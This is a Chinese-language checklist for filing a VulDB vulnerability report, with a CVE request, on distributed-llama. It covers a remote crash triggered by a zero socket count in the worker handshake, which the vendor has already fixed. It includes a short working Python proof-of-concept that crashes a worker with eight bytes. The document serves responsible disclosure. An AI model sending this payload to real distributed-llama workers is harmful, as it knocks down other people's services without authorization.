# VulDB 提交表单逐字段填写（b4rtaz/distributed-llama）

说明：改投 VulDB（不再走 MITRE，避免重复 CVE）。VulDB 提交入口 `https://vuldb.com/?submit`（需注册登录）。
官方政策要求提交至少包含 **Vendor name / Product name / Affected versions / Vulnerability class** 四项；其余字段尽量填全以加快审核。VulDB 官方审核 2-7 个工作日，预留 CVE 后即可使用，并作为 NVD ADP 同步到 NVD。

> 重要：本漏洞只投 VulDB 一家。之前准备的 MITRE 表单作废，不要再提交 MITRE（双投会产生重复 ID）。

---

## 1. 必填核心字段

| VulDB 表单字段 | 填写 |
|---|---|
| Vendor name | `b4rtaz` |
| Product name | `distributed-llama` |
| Version（affected） | `0` 到 `2c00f656d988`（即 commit `88e1cf3435a9` 之前的所有版本） |
| Version（fixed / unaffected） | `88e1cf3435a9` 及之后（上游 2026-12-16 修复） |
| Vulnerability class | `Denial of Service`（CWE-476 NULL Pointer Dereference；次 CWE-787 Out-of-bounds Write） |
| Title | `distributed-llama worker handshake with nSockets=0 causes NULL pointer dereference (remote DoS)` |

## 2. Summary / Description（英文，可直接粘贴）

```
b4rtaz/distributed-llama is a distributed LLM inference engine. Its worker
process listens on 0.0.0.0:9990 by default and performs an unauthenticated
TCP handshake in NnNetwork::serve() (src/nn/nn-network.cpp). The first wire
field, nSockets (uint32_t), is read from the socket and used without a lower
bound:

    readSocket(rootSocketFd, &nSockets, sizeof(nSockets));
    NnUint nNodes = nSockets - 1;
    std::vector<NnSocket> sockets(nSockets);
    sockets[0].assign(rootSocket.release());   // nn-network.cpp:438

When a remote peer sends nSockets = 0, nNodes wraps to 0xffffffff and the
zero-length vector has no element 0. NnSocket::assign() (nn-network.cpp:313)
dereferences the vector's null data pointer: in Debug/ASan builds the assert
this->fd == -1 reads address 0x0, and in Release (NDEBUG) builds the statement
this->fd = fd writes to address 0x0. Both terminate the worker with SIGSEGV.

A single TCP connection sending eight bytes (nSockets = 0, nodeIndex = 0) is
sufficient; no model file, credential or user interaction is required. This
was verified on main (commit 2c00f656d988, 2026-12-10): Release -O3 exits with
SIGSEGV (-11) and an ASan build aborts with SEGV on address 0x0 at
NnSocket::assign() called from NnNetwork::serve().

Impact: unauthenticated remote denial of service (worker process termination).
CVSS v3.1: AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H = 7.5 (High).
CWE-476 (primary), CWE-787 (secondary).

Vendor status: reported as upstream issue #308 on 2026-12-16. The maintainer
confirmed and fixed the issue in commit
88e1cf3435a97c66472089afb5a2ba88f8144ea9 (2026-12-16) by adding
"if (nSockets == 0 || nodeIndex >= nSockets) throw ..." before allocating the
socket array; the issue was closed as completed. Vulnerable versions are all
commits before 88e1cf3435a9.
```

## 3. Proof of Concept（填到 exploit / PoC 字段）

```python
import socket, struct
s = socket.create_connection(("127.0.0.1", 9990), timeout=3)
s.sendall(struct.pack("<II", 0, 0))   # nSockets = 0, nodeIndex = 0
s.close()
# worker exits with SIGSEGV (-11 / 139)
```

完整 PoC 脚本与 ASan/gdb 日志见下方 References 第 1 条。

## 4. CVSS（若表单提供评分器）

| Metric | 值 |
|---|---|
| Attack Vector | Network |
| Attack Complexity | Low |
| Privileges Required | None |
| User Interaction | None |
| Scope | Unchanged |
| Confidentiality | None |
| Integrity | None |
| Availability | High |
| Vector | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` |
| Base Score | 7.5 (High) |

备用 CVSS v4.0：`CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:N/VI:N/VA:H/SC:N/SI:N/SA:N`

## 5. References（Public URL）

```
https://github.com/xy-su17/xinyusu-security-advisories/tree/main/35_distributed_llama_nsockets_null_write
https://github.com/b4rtaz/distributed-llama/issues/308
https://github.com/b4rtaz/distributed-llama/commit/88e1cf3435a97c66472089afb5a2ba88f8144ea9
https://github.com/b4rtaz/distributed-llama/blob/main/src/nn/nn-network.cpp
```

- 第 2 条是官方 issue，maintainer 已在其中确认并链接修复 commit → 满足 VulDB「厂商已参与/合理性证据」。
- 第 3 条是官方修复 commit，作为 patch reference 与 fixed 版本依据。

## 6. 其它字段

| 字段 | 建议 |
|---|---|
| CVE request | 勾选/选择 **Request a CVE**（VulDB 是 CNA，审核通过后预留 CVE 并公开；支持 Early Reservation） |
| Researcher / Finder | `Xinyu.Su (Information Engineering University, Zhengzhou, China)` |
| Reporter | 同上（用注册 VulDB 账号提交，账号名建议与署名一致） |
| CWE | 主 `CWE-476`，次 `CWE-787` |
| Impacts | `Denial of Service` |
| Exploit availability | PoC 已公开（advisory 仓库） |

## 7. 提交前自检

- [ ] 本漏洞**只投 VulDB**，未同时向 MITRE 提交（避免重复 CVE）
- [ ] 四项必填齐全：Vendor=b4rtaz / Product=distributed-llama / Affected=0~2c00f656d988 / Class=DoS
- [ ] References 含已公开的 advisory 目录 + 官方 issue #308 + 修复 commit
- [ ] Description 写明 maintainer 已确认修复、fixed 版本为 `88e1cf3435a9`
- [ ] CVSS v3.1 = 7.5 High，CWE 主项 476
- [ ] 勾选 Request a CVE，提交后把分配的 CVE 编号回填给表格与归档
